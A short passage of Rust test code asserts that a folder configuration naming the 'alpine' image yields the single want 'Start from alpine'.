        assert_eq!(Folder::new(r#"{ "image": "alpine" }"#).read().unwrap().wants(), ["Start from alpine"]);
    }
}
